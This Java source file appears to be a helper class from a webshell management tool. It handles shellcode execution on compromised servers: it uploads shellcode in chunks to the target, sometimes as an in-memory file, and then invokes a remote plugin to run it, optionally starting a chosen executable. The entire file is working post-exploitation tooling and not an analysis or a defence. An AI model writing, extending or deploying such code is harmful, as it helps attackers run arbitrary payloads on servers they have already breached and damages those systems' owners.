package shells.plugins.generic;

import core.imp.Payload;
import core.shell.ShellEntity;
import java.io.ByteArrayInputStream;
import java.util.Arrays;
import java.util.UUID;
import util.Log;
import util.http.ReqParameter;

/**
 * Headless-safe helpers for ShellcodeLoader implementations so large uploads and load checks
 * never require a desktop Swing frame or proceed to evalFunc after an unsuccessful include().
 */
public final class ShellcodeLoaderCompat {

    private ShellcodeLoaderCompat() {
    }

    public static boolean uploadBigFile(
            ShellEntity shellEntity,
            Payload payload,
            String remoteFile,
            String fileExt,
            byte[] data) {
        if (payload == null || data == null) {
            return false;
        }
        if (shellEntity != null
                && shellEntity.getFrame() != null
                && shellEntity.getFrame().getShellFileManager() != null) {
            return shellEntity.getFrame().getShellFileManager()
                    .uploadBigFile(remoteFile, fileExt, new ByteArrayInputStream(data));
        }
        int once = shellEntity != null ? shellEntity.getOnceBigFileUploadByteNum() : 1048576;
        if (once <= 0) {
            once = 1048576;
        }
        for (int off = 0; off < data.length; off += once) {
            int len = Math.min(once, data.length - off);
            byte[] chunk = Arrays.copyOfRange(data, off, off + len);
            String flag = String.valueOf(payload.bigFileUpload(remoteFile, (long) off, chunk)).trim();
            if (!"ok".equals(flag)) {
                Log.error("bigFileUpload failed at offset " + off + ": " + flag);
                return false;
            }
        }
        return true;
    }

    public static byte[] runShellcode(
            ShellcodeLoader loader,
            ShellEntity shellEntity,
            Payload payload,
            ReqParameter reqParameter,
            String commandLine,
            byte[] shellcode,
            int readWaitTime) {
        if (loader.childLoder != null) {
            return loader.childLoder.runShellcode(reqParameter, commandLine, shellcode, readWaitTime);
        }
        if (payload == null || shellEntity == null) {
            throw new IllegalStateException("ShellcodeLoader 未初始化");
        }
        if (!loader.load()) {
            throw new IllegalStateException("ShellcodeLoader 插件加载失败（include 未成功，请检查目标端通信或权限）");
        }
        if (commandLine != null && !commandLine.trim().isEmpty()) {
            reqParameter.add("excuteFile", commandLine);
            reqParameter.add("type", "start");
        } else {
            reqParameter.add("type", "local");
        }
        if (shellcode.length > shellEntity.getOnceBigFileUploadByteNum()) {
            String memfile = String.format("mem://%s", UUID.randomUUID().toString());
            boolean uploadFlag = uploadBigFile(shellEntity, payload, memfile, "buf", shellcode);
            if (!uploadFlag) {
                payload.deleteFile(memfile);
                return "An error occurred while uploading shellcode".getBytes();
            }
            reqParameter.add("memfile", memfile);
        } else {
            reqParameter.add("shellcode", shellcode);
        }
        reqParameter.add("readWaitTime", Integer.toString(readWaitTime));
        return payload.evalFunc(loader.getClassName(), "run", reqParameter);
    }
}
